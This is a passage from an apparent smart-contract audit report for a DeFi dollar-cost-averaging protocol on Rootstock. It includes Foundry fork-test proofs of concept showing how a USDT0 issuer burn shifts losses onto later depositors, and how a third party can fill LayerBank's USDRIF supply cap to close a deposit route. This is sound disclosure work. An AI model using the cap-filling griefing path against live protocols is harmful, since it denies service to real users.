  --fork-url https://public-node.rsk.co --fork-block-number 9417899 -j 1 -vv
```

```text
[PASS] test_T0_usdt0BlocklistFactsByBehaviour() (gas: 496815)
[PASS] test_T1a_idleHandlerBlocked_noPrincipalExitAndNoBuys() (gas: 1489577)
  T1a batch revert: STF
[PASS] test_T1b_idleHandlerBurned_principalGoneAndLossMovesToLaterDepositor() (gas: 1678201)
  USDT0 removed from idle handler (6 dp): 2700000000
[PASS] test_T1c_oftContractBurn_noBlockNeeded() (gas: 1628566)
[PASS] test_T2_layerBankHandlerBlocked_onlyShareExitSurvives() (gas: 1599124)
  T2 batch revert: STF
[PASS] test_T4_blockingTheDepositorDoesNotStopConversion() (gas: 761012)
Suite result: ok. 6 passed; 0 failed; 0 skipped
```

Purchase side, on the repo's `DcaDappTest` fixture. Save `IdlePurchaseAfterBurn.t.sol` (below) under `test/poc/`; the test burns the handler's mock balance in place of the issuer. Run on both idle lanes:

```solidity
FOUNDRY_OPTIMIZER=false SWAP_TYPE=mocSwaps LENDING_PROTOCOL=none EXPECTED_LENDING_PROTOCOL=none STABLECOIN_TYPE=DOC \
  forge test --match-path test/poc/IdlePurchaseAfterBurn.t.sol -vv
FOUNDRY_OPTIMIZER=false SWAP_TYPE=dexSwaps LENDING_PROTOCOL=none EXPECTED_LENDING_PROTOCOL=none STABLECOIN_TYPE=USDRIF \
  forge test --match-path test/poc/IdlePurchaseAfterBurn.t.sol -vv
```

```solidity
mocSwaps / DOC:    [PASS] test_routinePurchaseSpendsLaterDepositorsCash() (gas: 386317)
dexSwaps / USDRIF: [PASS] test_routinePurchaseSpendsLaterDepositorsCash() (gas: 445568)
```

On a lending lane the test reports `[SKIP]`.

**test/usdt0fork/Usdt0IssuerBlockFork.t.sol**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {console2} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ILendingHandler} from "../../src/interfaces/ILendingHandler.sol";
import {Usdt0ForkBase, IUSDT0, IAavePoolLike} from "./Usdt0ForkBase.sol";

/**
 * Live-USDT0 fork tests: the token's issuer powers (T0), an issuer block and burn of the idle USDT0 handler
 * (T1a, T1b), a burn through `oftContract` with no block (T1c), the LayerBank contrast (T2), and a block on
 * the depositor alone (T4). Production contracts from DeployFinal.deployStack with the launch mainnet config,
 * against the live USDT0 proxy, SwapRouter02, the launch pools, the MoC oracle and the LayerBank Pool, at
 * block 9417899. The USDT0 owner is impersonated (vm.prank) only to call its own admin functions inside the
 * local fork.
 */
contract Usdt0IssuerBlockForkTest is Usdt0ForkBase {
    uint256 internal constant DEP = 1_000e6;
    uint256 internal constant BUY = 100e6;

    uint64 internal a;
    uint64 internal b;
    uint64 internal c;

    function _ids2(uint64 x, uint64 y) internal pure returns (uint64[] memory r) {
        r = new uint64[](2);
        r[0] = x;
        r[1] = y;
    }

    /// Three users fund idle USDT0 schedules and one live purchase runs.
    function _seedIdleAndBuyOnce() internal {
        _fund(USDT0, alice, DEP);
        _fund(USDT0, bob, DEP);
        _fund(USDT0, carol, DEP);
        a = _create(alice, USDT0, IDLE, DEP, BUY);
        b = _create(bob, USDT0, IDLE, DEP, BUY);
        c = _create(carol, USDT0, IDLE, DEP, BUY);
        assertEq(IERC20(USDT0).balanceOf(usdt0Idle), 3 * DEP, "pooled at one address");
        _batch(USDT0, IDLE, _ids(a, b, c));
        assertEq(IERC20(USDT0).balanceOf(usdt0Idle), 3 * (DEP - BUY), "one live purchase ran");
    }

    function _createFor(address who) internal returns (uint64) {
        _fund(USDT0, who, DEP);
        return _create(who, USDT0, IDLE, DEP, BUY);
    }

    // ---------------------------------------------------------------- T0: token facts by behaviour

    function test_T0_usdt0BlocklistFactsByBehaviour() public {
        _fund(USDT0, alice, 100e6);
        _fund(USDT0, bob, 100e6);

        // A contract address can be blocked.
        _block(usdt0Idle);

        // A blocked recipient is not checked.
        _block(carol);
        vm.prank(alice);
        IERC20(USDT0).transfer(carol, 10e6);
        assertEq(IERC20(USDT0).balanceOf(carol), 10e6, "blocked recipient received");

        // A blocked sender reverts.
        vm.prank(carol);
        vm.expectRevert(FROM_BLOCKED);
        IERC20(USDT0).transfer(alice, 1e6);

        // transferFrom reverts when the spender is blocked, even for an unblocked `from`.
        vm.prank(alice);
        IERC20(USDT0).approve(carol, 50e6);
        vm.prank(carol);
        vm.expectRevert(SENDER_BLOCKED);
        IERC20(USDT0).transferFrom(alice, bob, 1e6);

        // destroyBlockedFunds removes the whole balance and lowers supply by it.
        uint256 supplyBefore = IUSDT0(USDT0).totalSupply();
        vm.prank(USDT0_OWNER);
        IUSDT0(USDT0).destroyBlockedFunds(carol);
        assertEq(IERC20(USDT0).balanceOf(carol), 0, "blocked balance removed");
        assertEq(supplyBefore - IUSDT0(USDT0).totalSupply(), 10e6, "supply fell by that amount");
    }

    // ---------------------------------------------------------------- T1: idle handler blocked, burned

    /// While the idle handler is blocked, no idle user has a principal exit and buys stop.
    function test_T1a_idleHandlerBlocked_noPrincipalExitAndNoBuys() public {
        _seedIdleAndBuyOnce();
        uint256 aliceRbtc = dcaManager.getAccumulatedRbtcBalance(alice, USDT0, IDLE);
        assertGt(aliceRbtc, 0, "first purchase credited rBTC");

        _block(usdt0Idle);
        vm.warp(block.timestamp + PERIOD);

        vm.prank(alice);
        vm.expectRevert(FROM_BLOCKED);
        dcaManager.withdrawToken(USDT0, a, BUY);
        vm.prank(bob);
        vm.expectRevert(FROM_BLOCKED);
        dcaManager.deleteDcaSchedule(USDT0, b, 0);
        vm.prank(carol);
        vm.expectRevert(FROM_BLOCKED);
        dcaManager.withdrawToken(USDT0, c, type(uint256).max);

        (bool ok, string memory why) = _tryBatch(USDT0, IDLE, _ids(a, b, c));
        assertFalse(ok, "due batch must revert while the handler is blocked");
        console2.log("T1a batch revert:", why);

        // Causality: with the block lifted, the same exit works.
        uint256 snap = vm.snapshot();
        _unblock(usdt0Idle);
        vm.prank(bob);
        dcaManager.deleteDcaSchedule(USDT0, b, 0);
        assertEq(IERC20(USDT0).balanceOf(bob), DEP - BUY, "contrast: bob exits when unblocked");
        vm.revertTo(snap);

        // rBTC bought before the block is still claimable (WRBTC path, no USDT0 moves).
        (address[] memory tk, uint256[] memory rt) = _pair(USDT0, IDLE);
        uint256 nativeBefore = alice.balance;
        vm.prank(alice);
        dcaManager.withdrawAllAccumulatedRbtc(tk, rt);
        assertEq(alice.balance - nativeBefore, aliceRbtc, "pre-block rBTC still claimable");
    }

    /// After destroyBlockedFunds the books still show principal that nothing backs. While the handler stays
    /// blocked, new deposits revert too; once it is unblocked, a later depositor's cash pays an earlier claim.
    function test_T1b_idleHandlerBurned_principalGoneAndLossMovesToLaterDepositor() public {
        _seedIdleAndBuyOnce();
        _block(usdt0Idle);

        uint256 burned = IERC20(USDT0).balanceOf(usdt0Idle);
        vm.prank(USDT0_OWNER);
        IUSDT0(USDT0).destroyBlockedFunds(usdt0Idle);
        assertEq(IERC20(USDT0).balanceOf(usdt0Idle), 0, "handler USDT0 removed");
        console2.log("USDT0 removed from idle handler (6 dp):", burned);

        assertEq(_tokenBalance(USDT0, a), DEP - BUY, "alice still booked");
        assertEq(_tokenBalance(USDT0, b), DEP - BUY, "bob still booked");
        assertEq(_tokenBalance(USDT0, c), DEP - BUY, "carol still booked");

        // Still blocked: the handler is msg.sender of the deposit pull, so a new deposit reverts.
        address dave = makeAddr("dave");
        _fund(USDT0, dave, DEP);
        vm.startPrank(dave);
        IERC20(USDT0).approve(usdt0Idle, DEP);
        vm.expectRevert(SENDER_BLOCKED);
        dcaManager.createDcaSchedule(USDT0, DEP, BUY, PERIOD, IDLE);
        vm.stopPrank();

        // Unblocked: the handler pays from an empty balance.
        _unblock(usdt0Idle);
        vm.prank(alice);
        vm.expectRevert();
        dcaManager.withdrawToken(USDT0, a, BUY);

        // Deposits are open, so a new depositor's cash is the only cash, and an earlier claimant takes it.
        vm.prank(dave);
        dcaManager.createDcaSchedule(USDT0, DEP, BUY, PERIOD, IDLE);
        uint64 d = uint64(dcaManager.getSchedulesCreatedCount());
        vm.prank(bob);
        dcaManager.withdrawToken(USDT0, b, DEP - BUY);
        assertEq(IERC20(USDT0).balanceOf(bob), DEP - BUY, "bob paid in full");
        assertEq(IERC20(USDT0).balanceOf(usdt0Idle), BUY, "only BUY of dave's DEP remains");
        assertEq(_tokenBalance(USDT0, d), DEP, "dave booked DEP");
    }

    /// The USDT0 owner can point `oftContract` at any address, which can then burn any amount from any unblocked holder
    /// with no block. The handler stays unblocked, so the next deposit pays an earlier claim at once.
    function test_T1c_oftContractBurn_noBlockNeeded() public {
        _seedIdleAndBuyOnce();
        address burner = makeAddr("ownerChosenOftContract");
        vm.prank(USDT0_OWNER);
        IUSDT0(USDT0).setOFTContract(burner);

        uint256 cash = IERC20(USDT0).balanceOf(usdt0Idle);
        vm.prank(burner);
        IUSDT0(USDT0).crosschainBurn(usdt0Idle, cash);
        assertEq(IERC20(USDT0).balanceOf(usdt0Idle), 0, "handler USDT0 burned");
        assertFalse(IUSDT0(USDT0).isBlocked(usdt0Idle), "handler never blocked");
        assertEq(_tokenBalance(USDT0, b), DEP - BUY, "bob still booked");

        address dave = makeAddr("dave");
        uint64 d = _createFor(dave);
        vm.prank(bob);
        dcaManager.withdrawToken(USDT0, b, DEP - BUY);
        assertEq(IERC20(USDT0).balanceOf(bob), DEP - BUY, "bob paid in full from dave's deposit");
        assertEq(IERC20(USDT0).balanceOf(usdt0Idle), BUY, "only BUY of dave's DEP remains");
        assertEq(_tokenBalance(USDT0, d), DEP, "dave booked DEP");
    }

    // ---------------------------------------------------------------- T2: contrast, LayerBank handler

    function test_T2_layerBankHandlerBlocked_onlyShareExitSurvives() public {
        _fund(USDT0, alice, DEP);
        _fund(USDT0, bob, DEP);
        a = _create(alice, USDT0, LB, DEP, BUY);
        b = _create(bob, USDT0, LB, DEP, BUY);
        assertEq(IERC20(USDT0).balanceOf(usdt0Lb), 0, "LayerBank handler holds no idle USDT0");

        _block(usdt0Lb);

        // Redemptions pay the handler first (LayerBankHandler.sol:94), so the onward payment reverts.
        vm.prank(alice);
        vm.expectRevert(FROM_BLOCKED);
        dcaManager.withdrawToken(USDT0, a, BUY);

        (bool ok, string memory why) = _tryBatch(USDT0, LB, _ids2(a, b));
        assertFalse(ok, "LayerBank batch must revert while the handler is blocked");
        console2.log("T2 batch revert:", why);

        // The receipt-token exit still works, and the user can redeem at LayerBank directly.
        uint256 aBefore = IERC20(A_USDT0).balanceOf(alice);
        vm.prank(alice);
        dcaManager.withdrawLendingShares(USDT0, LB);
        uint256 aGot = IERC20(A_USDT0).balanceOf(alice) - aBefore;
        assertApproxEqAbs(aGot, DEP, 2, "alice received her aTokens");
        vm.prank(alice);
        IAavePoolLike(LB_POOL).withdraw(USDT0, type(uint256).max, alice);
        assertApproxEqAbs(IERC20(USDT0).balanceOf(alice), DEP, 2, "alice redeemed at LayerBank");

        // destroyBlockedFunds on the LayerBank handler finds almost nothing to remove.
        vm.prank(USDT0_OWNER);
        IUSDT0(USDT0).destroyBlockedFunds(usdt0Lb);
        uint256 bobShares = ILendingHandler(usdt0Lb).getUserShares(bob);
        assertGt(bobShares, 0, "bob's position is in aTokens, untouched");
        vm.prank(bob);
        dcaManager.withdrawLendingShares(USDT0, LB);
        assertApproxEqAbs(IERC20(A_USDT0).balanceOf(bob), DEP, 2, "bob exits through aTokens too");
    }

    // ---------------------------------------------------------------- T4: block on the depositor only

    /// Blocking the depositor's own address does not reach the USDT0 it parked in the shared idle handler:
    /// purchases for its schedule continue and the rBTC leaves as native coin.
    function test_T4_blockingTheDepositorDoesNotStopConversion() public {
        address eve = makeAddr("eve");
        uint64 e = _createFor(eve);
        _batch(USDT0, IDLE, _ids(e));
        assertEq(IERC20(USDT0).balanceOf(usdt0Idle), DEP - BUY, "eve's remaining USDT0 sits in the shared handler");

        _block(eve);
        assertEq(IERC20(USDT0).balanceOf(eve), 0, "nothing at eve's address for the issuer to burn");

        vm.warp(block.timestamp + PERIOD);
        _batch(USDT0, IDLE, _ids(e));
        assertEq(IERC20(USDT0).balanceOf(usdt0Idle), DEP - 2 * BUY, "second purchase ran for the blocked depositor");

        uint256 credit = dcaManager.getAccumulatedRbtcBalance(eve, USDT0, IDLE);
        (address[] memory t, uint256[] memory r) = _pair(USDT0, IDLE);
        uint256 nativeBefore = eve.balance;
        vm.prank(eve);
        dcaManager.withdrawAllAccumulatedRbtc(t, r);
        assertEq(eve.balance - nativeBefore, credit, "blocked depositor withdraws native rBTC");
        assertTrue(IUSDT0(USDT0).isBlocked(eve), "still blocked throughout");
    }
}
```

**test/usdt0fork/Usdt0ForkBase.sol**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {Test, console2} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {DeployFinal} from "../../script/DeployFinal.s.sol";
import {DcaManager} from "../../src/DcaManager.sol";
import {OperationsAdmin} from "../../src/OperationsAdmin.sol";
import {IDcaManager} from "../../src/interfaces/IDcaManager.sol";

/// @dev Live USDT0 (TetherTokenOFTExtension) admin surface, from verified source
///      TetherToken.sol:47-95, WithBlockedList.sol:24-38 and OFTExtension.sol:26-50.
interface IUSDT0 {
    function owner() external view returns (address);
    function isBlocked(address) external view returns (bool);
    function addToBlockedList(address) external;
    function removeFromBlockedList(address) external;
    function destroyBlockedFunds(address) external;
    function oftContract() external view returns (address);
    function crosschainBurn(address from, uint256 amount) external;
    function setOFTContract(address oft) external;
    function totalSupply() external view returns (uint256);
}

interface IAavePoolLike {
    function withdraw(address asset, uint256 amount, address to) external returns (uint256);
}

interface IScaled {
    function scaledBalanceOf(address) external view returns (uint256);
}

/// @dev Runs the production `DeployFinal.deployStack` with the launch mainnet config
///      (`_mainnetConfig`), as a MAINNET-environment deploy, so launch fees, paths, floors,
///      min purchase amounts and the 7-day period apply. The test contract is the
///      broadcaster and therefore the owner of all eight contracts; the Safe stays pending.
contract Usdt0ForkDeployHarness is DeployFinal {
    constructor(address intendedOwner, address feeCollector) {
        environment = Environment.MAINNET;
        adminAddresses[Environment.MAINNET] = intendedOwner;
        feeCollectorAddresses[Environment.MAINNET] = feeCollector;
    }

    function launchConfig() external view returns (FinalNetworkConfig memory) {
        return _mainnetConfig();
    }
}

abstract contract Usdt0ForkBase is Test {
    // Rootstock mainnet
    address internal constant USDT0 = 0x779Ded0c9e1022225f8E0630b35a9b54bE713736;
    address internal constant USDT0_OWNER = 0x425d1D17C33bdc0615eA18D1b18CCA7e14bEeb58;
    address internal constant USDRIF = 0x3A15461d8aE0F0Fb5Fa2629e9DA7D66A794a6e37;
    address internal constant WRBTC = 0x542fDA317318eBF1d3DEAf76E0b632741A7e677d;
    address internal constant ROUTER = 0x0B14ff67f0014046b4b99057Aec4509640b3947A;
    address internal constant LB_POOL = 0x526D06c65777eA6D56d7a1Dd47cD79230dDf72E9;
    address internal constant A_USDT0 = 0x6bE7d4cfCe825b106aa88F6916A412c5af230Ec0;
    uint256 internal constant FORK_BLOCK = 9417899;

    address internal constant SAFE = address(0x5AFE);
    uint256 internal constant IDLE = 0;
    uint256 internal constant LB = 1;
    uint256 internal constant PERIOD = 7 days;

    bytes internal constant FROM_BLOCKED = bytes("TetherToken: from is blocked");
    bytes internal constant SENDER_BLOCKED = bytes("Blocked: msg.sender is blocked");

    DcaManager internal dcaManager;
    OperationsAdmin internal opsAdmin;
    address internal usdt0Idle;
    address internal usdt0Lb;
    address internal usdrifIdle;
    address internal usdrifLb;
    address internal swapper;
    address internal feeCollector;
    address internal alice;
    address internal bob;
    address internal carol;

    function setUp() public virtual {
        // Fork-only: skipped (not failed) when the suite runs without --fork-url.
        if (block.chainid != 30) {
            vm.skip(true);
            return;
        }
        require(block.number == FORK_BLOCK, "pin --fork-block-number 9417899");

        swapper = makeAddr("swapper");
        feeCollector = makeAddr("feeCollector");
        alice = makeAddr("alice");
        bob = makeAddr("bob");
        carol = makeAddr("carol");

        vm.setEnv("REAL_DEPLOYMENT", "false");
        vm.setEnv("LENDING_PROTOCOL", "layerbank");
        vm.setEnv("INITIAL_SWAPPER", vm.toString(swapper));

        Usdt0ForkDeployHarness harness = new Usdt0ForkDeployHarness(SAFE, feeCollector);
        DeployFinal.FinalStack memory stack = harness.deployStack(harness.launchConfig());
        dcaManager = stack.dcaManager;
        opsAdmin = stack.operationsAdmin;
        usdt0Idle = stack.usdt0Idle;
        usdt0Lb = stack.usdt0LayerBank;
        usdrifIdle = stack.usdrifIdle;
        usdrifLb = stack.usdrifLayerBank;

        assertEq(opsAdmin.getHandler(USDT0, IDLE), usdt0Idle, "usdt0 idle wiring");
        assertEq(opsAdmin.getHandler(USDT0, LB), usdt0Lb, "usdt0 lb wiring");
        assertEq(IUSDT0(USDT0).owner(), USDT0_OWNER, "live USDT0 owner");
        assertFalse(IUSDT0(USDT0).isBlocked(ROUTER), "router starts unblocked");
    }

    // ---------------------------------------------------------------- helpers

    /// @dev `deal` writes the live proxy's ERC20 balance slot; the assert proves it landed.
    function _fund(address token, address to, uint256 amount) internal {
        uint256 before = IERC20(token).balanceOf(to);
        deal(token, to, before + amount);
        assertEq(IERC20(token).balanceOf(to), before + amount, "deal did not land");
    }

    function _create(address user, address token, uint256 route, uint256 deposit, uint256 purchase)
        internal
        returns (uint64 id)
    {
        address handler = opsAdmin.getHandler(token, route);
        vm.startPrank(user);
        IERC20(token).approve(handler, deposit);
        dcaManager.createDcaSchedule(token, deposit, purchase, PERIOD, route);
        vm.stopPrank();
        id = uint64(dcaManager.getSchedulesCreatedCount());
    }

    function _ids(uint64 a) internal pure returns (uint64[] memory r) {
        r = new uint64[](1);
        r[0] = a;
    }

    function _ids(uint64 a, uint64 b, uint64 c) internal pure returns (uint64[] memory r) {
        r = new uint64[](3);
        r[0] = a;
        r[1] = b;
        r[2] = c;
    }

    function _batchOf(address token, uint256 route, uint64[] memory ids)
        internal
        pure
        returns (IDcaManager.Batch memory)
    {
        return IDcaManager.Batch({scheduleIds: ids, token: token, routeIndex: route, minRbtcOut: 0, quotedStablecoinIn: 0});
    }

    /// @dev Low-level call so the test can both assert failure and print the live revert reason.
    function _tryBatch(address token, uint256 route, uint64[] memory ids) internal returns (bool ok, string memory why) {
        vm.prank(swapper);
        bytes memory ret;
        (ok, ret) = address(dcaManager).call(abi.encodeCall(IDcaManager.batchBuyRbtc, (_batchOf(token, route, ids))));
        why = ok ? "" : _reason(ret);
    }

    function _batch(address token, uint256 route, uint64[] memory ids) internal {
        (bool ok, string memory why) = _tryBatch(token, route, ids);
        assertTrue(ok, string.concat("batch should succeed, reverted: ", why));
    }

    function _reason(bytes memory ret) internal pure returns (string memory) {
        if (ret.length >= 68 && bytes4(ret) == bytes4(0x08c379a0)) {
            bytes memory body = new bytes(ret.length - 4);
            for (uint256 i; i < body.length; ++i) {
                body[i] = ret[i + 4];
            }
            return abi.decode(body, (string));
        }
        return string.concat("raw:", vm.toString(ret));
    }

    function _tokenBalance(address token, uint64 id) internal view returns (uint256) {
        return dcaManager.getDcaSchedule(token, id).tokenBalance;
    }

    function _pair(address token, uint256 route) internal pure returns (address[] memory t, uint256[] memory r) {
        t = new address[](1);
        r = new uint256[](1);
        t[0] = token;
        r[0] = route;
    }

    function _block(address who) internal {
        vm.prank(USDT0_OWNER);
        IUSDT0(USDT0).addToBlockedList(who);
        assertTrue(IUSDT0(USDT0).isBlocked(who), "block did not land");
    }

    function _unblock(address who) internal {
        vm.prank(USDT0_OWNER);
        IUSDT0(USDT0).removeFromBlockedList(who);
    }
}
```

**test/poc/IdlePurchaseAfterBurn.t.sol**

```solidity
// SPDX-License-Identifier: BUSL-1.1
pragma solidity 0.8.36;

import {DcaDappTest} from "../unit/DcaDappTest.t.sol";
import {IPurchaseRbtc} from "../../src/interfaces/IPurchaseRbtc.sol";
import {MockStablecoin} from "../mocks/MockStablecoin.sol";
import {MIN_PURCHASE_PERIOD} from "../../script/Constants.sol";

/// @notice After an external removal of an idle handler's cash, a routine batch for an earlier user's
///         schedule is paid with a later depositor's stablecoin. No earlier user acts.
contract IdlePurchaseAfterBurnTest is DcaDappTest {
    function test_routinePurchaseSpendsLaterDepositorsCash() public {
        if (!isNone) vm.skip(true); // idle routes only (LENDING_PROTOCOL=none)
        uint64 oldId = _lastScheduleId(); // USER's schedule from setUp: AMOUNT_TO_DEPOSIT booked
        address h = address(stablecoinHandler);
        uint256 booked = dcaManager.getDcaSchedule(address(stablecoin), oldId).tokenBalance;
        assertEq(stablecoin.balanceOf(h), booked, "handler cash covers the only schedule");

        // External removal of the handler's whole balance (stands in for an issuer burn).
        uint256 cash = stablecoin.balanceOf(h);
        vm.prank(h);
        MockStablecoin(address(stablecoin)).burn(cash);
        assertEq(stablecoin.balanceOf(h), 0, "cash gone");
        assertEq(dcaManager.getDcaSchedule(address(stablecoin), oldId).tokenBalance, booked, "book unchanged");

        // Deposits stay open: a later user funds a schedule.
        address later = makeAddr("laterDepositor");
        uint256 dep = 1000 ether;
        MockStablecoin(address(stablecoin)).mint(later, dep);
        vm.startPrank(later);
        stablecoin.approve(h, dep);
        dcaManager.createDcaSchedule(address(stablecoin), dep, AMOUNT_TO_SPEND, MIN_PURCHASE_PERIOD, s_routeIndex);
        vm.stopPrank();
        uint64 laterId = uint64(dcaManager.getSchedulesCreatedCount());
        assertEq(stablecoin.balanceOf(h), dep, "only the later deposit is cash");

        // The swapper's routine batch buys for the EARLIER user's schedule.
        uint256 creditBefore = IPurchaseRbtc(h).getAccumulatedRbtcBalance(USER);
        buyRbtcOne(oldId);

        assertGt(IPurchaseRbtc(h).getAccumulatedRbtcBalance(USER) - creditBefore, 0, "earlier user credited rBTC");
        assertEq(stablecoin.balanceOf(h), dep - AMOUNT_TO_SPEND, "paid from the later depositor's cash");
        assertEq(dcaManager.getDcaSchedule(address(stablecoin), laterId).tokenBalance, dep, "later user still booked in full");
    }
}
```

## Recommendation

Track booked principal per `(token, route)` in `DcaManager`, updated at every `tokenBalance` write. On idle routes, refuse deposits and purchases while the handler's balance is below that total, so a shortfall stops new inflows and stops the swapper spending them. Withdrawals stay open, so after a partial burn the first users to exit are paid in full; pausing withdrawals on the pair is a governance choice the guide does not grant today (`AUDIT_GUIDE.md#L266-L267`):

```solidity
mapping(address token => mapping(uint256 route => uint256)) private s_bookedPrincipal;

// idle routes, before the handler pull in createDcaSchedule / depositToken and before a batch purchase
if (IERC20(token).balanceOf(address(handler)) < s_bookedPrincipal[token][route]) {
    revert DcaManager__HandlerCashShortfall(token, route);
}
```

State in the user docs that the idle USDT0 route has no exit under an issuer block, while the LayerBank route keeps `withdrawLendingShares`.

## Team Response

Acknowledged.

The mechanics are correct. We acknowledge the finding and rate it Low/Informational under the external assumptions in `AUDIT_GUIDE.md` ("Listed stablecoins … remain correct and available").

USDT0's issuer is already a fully trusted party: the token is an upgradeable proxy, and its owner can change the implementation itself. Any contract that pools USDT0 carries this exposure, including the LayerBank aToken that backs our lending route. An issuer acting against the BitChill handler is an incident that needs a response, not a state the contracts can repair.

No contract change can recover burned funds. A per-route principal counter with a solvency check could stop deposits into a handler that no longer holds its principal, but it adds a storage write to every balance change on every idle route to guard against an action by a party the protocol already trusts. We will not add it.

When the owner becomes aware of issuer action against a handler, the owner will pause deposits on that pair. Deposits made before the pause remain exposed, and the length of that window depends on detection. Deposits stay paused until the handler is fully backed again; otherwise new deposits go to a new route. On event coverage: our indexers track `DcaManager__DcaScheduleCreated`, which carries the deposit amount, together with `DcaManager__TokenBalanceUpdated`, so the booked principal is complete.

Documented in `2164e5ad` (PR #198). `AUDIT_GUIDE.md` now states the consequence: idle handlers pay from the remaining cash in arrival order, so the loss falls on the users who withdraw or are bought for last, including those who deposited before the owner pauses deposits on that pair. `CUTOVER_RUNBOOK.md` has the response procedure. No contract change.

PR #206 (`8cf01e68`) adds a runbook step: once a shortfall is confirmed, the bot stops buying on that pair until the handler is whole again and any issuer block is lifted. Stopping purchases adds no withdrawal restriction. Withdrawals can still fail if the handler has too little cash or the issuer blocks transfers.

# [L-04] Filling LayerBank's USDRIF supply cap closes the USDRIF lending route to new deposits

## Severity

Low

## Location

`LayerBankHandler.sol#L76-L78`, `LendingHandler.sol#L143-L157`, `DcaManager.sol#L149`, `DcaManager.sol#L178`

## Summary

Every deposit on a LayerBank route is supplied to the LayerBank Pool in the same call. The live USDRIF reserve has a supply cap of 1,000,000 USDRIF, and at block 9,417,899 about 194,000 of it is free. Any account can supply that amount to LayerBank directly, keep its interest-bearing position, and from then on `createDcaSchedule` and `depositToken` on the USDRIF LayerBank route revert with Aave error `51` until suppliers withdraw or the cap is raised.

## Description

`createDcaSchedule` and `depositToken` call the route's handler (`DcaManager.sol#L149`, `#L178`). On a lending route the handler forwards the full deposit to the market and reverts unless the market takes all of it (`LendingHandler.sol#L143-L157`):

```solidity
// LayerBankHandler.sol:76-78
    function _protocolDeposit(uint256 stablecoinAmount) internal override {
        i_pool.supply(address(i_stablecoin), stablecoinAmount, address(this), 0);
    }
```

The Pool refuses a supply that would take the reserve above its cap (live `ValidationLogic.sol:77-85`, error `SUPPLY_CAP_EXCEEDED = "51"`):

```solidity
        require(
            supplyCap == 0 ||
                ((IAToken(reserveCache.aTokenAddress).scaledTotalSupply() + uint256(reserve.accruedToTreasury)).rayMul(
                    reserveCache.nextLiquidityIndex
                ) + amount) <=
                supplyCap * (10 ** reserveCache.reserveConfiguration.getDecimals()),
            Errors.SUPPLY_CAP_EXCEEDED
        );
```

The cap counts every supplier's position, not only BitChill's. At block 9,417,899 the cap is 1,000,000 USDRIF and the aToken supply is 805,906.63 USDRIF. In the PoC, after a 500 USDRIF BitChill schedule, one unrelated supplier adding 193,100 USDRIF leaves less than 50 USDRIF of room. The cap check also counts the treasury's accrued aTokens (`ValidationLogic.sol:80`), so it binds before the aToken supply alone reaches 1,000,000. The supplier keeps its aTokens and earns supply interest, so holding the cap full costs it only the use of the capital while the reserve has cash to repay it.

Purchases, withdrawals and `withdrawLendingShares` on existing positions do not supply and keep working. The idle USDRIF route accepts deposits.

The same refusal follows from two other states. The DOC reserve also has a supply cap (a 1,000,000 DOC cap with 61,385 DOC supplied at block 9,420,280), so the DOC LayerBank route closes the same way once its cap fills; the USDT0 reserve has no cap. A reserve that LayerBank freezes refuses `supply` (live `ValidationLogic.sol:74`, error `28`) while still allowing redemption and aToken transfers (`src/layerbank/README.md#L34`), so it closes deposits on that route the same way.

Nothing on BitChill's side reports the closure. `areDepositsPaused`, documented as "Whether new deposits to `(token, routeIndex)` are currently blocked" (`src/interfaces/IOperationsAdmin.sol#L154`, out of scope), still returns `false` for the pair (`OperationsAdmin.sol#L165-L167`), so a front end or integrator that checks it shows an open route whose every deposit reverts.

`AUDIT_GUIDE.md#L273-L275` assumes lending markets "remain correct and available" and says "External illiquidity or pauses can revert purchases or withdrawals". It names purchases and withdrawals, not a closed deposit route.

## Attack path

1. Bob opens a 500 USDRIF schedule on the USDRIF LayerBank route while the reserve has room.
2. An account with no BitChill position supplies 193,100 USDRIF straight to the LayerBank Pool and keeps its aTokens. Less than 50 USDRIF of cap room is left.
3. Alice calls `createDcaSchedule` for 100 USDRIF on the LayerBank route, and it reverts `51`. Bob's `depositToken` of 100 USDRIF reverts `51` as well.
4. Alice's schedule on the idle USDRIF route goes through, and Bob's `withdrawToken` returns his 500 USDRIF in full.

## Impact

No funds are lost. While the cap is full, no user can open or top up a USDRIF schedule on the LayerBank route, so new USDRIF deposits can only go to the idle route and earn no lending interest. The route stays closed until suppliers withdraw enough to open room or LayerBank raises the cap; accrued interest on existing positions only uses up more of the cap.

## Likelihood

Medium. The cap is 1,000,000 against 805,906.63 supplied, and the remaining room is about 9% of USDRIF's total supply of 2,141,824.55 at the same block. Filling it needs no permission and returns the filler's capital with interest. Accrued interest on existing LayerBank positions also counts against the cap (`ValidationLogic.sol:80-81`), so the room shrinks over time without new supply.

## Proof of concept

Save `LayerBankSupplyCapFork.t.sol` (below) under `test/usdt0fork/`, next to `Usdt0ForkBase.sol` from L-03. It runs only against a Rootstock mainnet fork; without `--fork-url`, `setUp` skips it. Run with forge 1.7.1, the version the repo's CI pins (`audit-reference/github/workflows/test.yml#L33`); the printed output, gas included, is from that version. forge 1.8.5 stops against `public-node.rsk.co` with `-32603 Internal server error` before any test runs.

```solidity
FOUNDRY_OPTIMIZER=false SWAP_TYPE=dexSwaps LENDING_PROTOCOL=layerbank EXPECTED_LENDING_PROTOCOL=layerbank STABLECOIN_TYPE=USDT0 \
  forge test --match-contract LayerBankSupplyCapForkTest \
  --fork-url https://public-node.rsk.co --fork-block-number 9417899 -j 1 -vv
```

```text
[PASS] test_thirdPartyFillsSupplyCap_lendingRouteRefusesDeposits() (gas: 2105449)
  USDRIF supply cap: 1000000.000000000000000000
  USDRIF supplied (aToken totalSupply): 805906.630049790151697671
  USDRIF total supply: 2141824.551651083542023390
  supplied by a third party to reach the cap: 193100.000000000000000000
Suite result: ok. 1 passed; 0 failed; 0 skipped
```

**test/usdt0fork/LayerBankSupplyCapFork.t.sol**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {Usdt0ForkBase} from "./Usdt0ForkBase.sol";

interface IPoolCapLike {
    function getConfiguration(address asset) external view returns (uint256);
    function supply(address asset, uint256 amount, address onBehalfOf, uint16 referralCode) external;
}

/**
 * Live-fork test: any supplier can fill the LayerBank USDRIF supply cap, after which the USDRIF LayerBank
 * route refuses every new schedule and deposit. Production DeployFinal stack, live LayerBank Pool, block 9417899.
 */
contract LayerBankSupplyCapForkTest is Usdt0ForkBase {
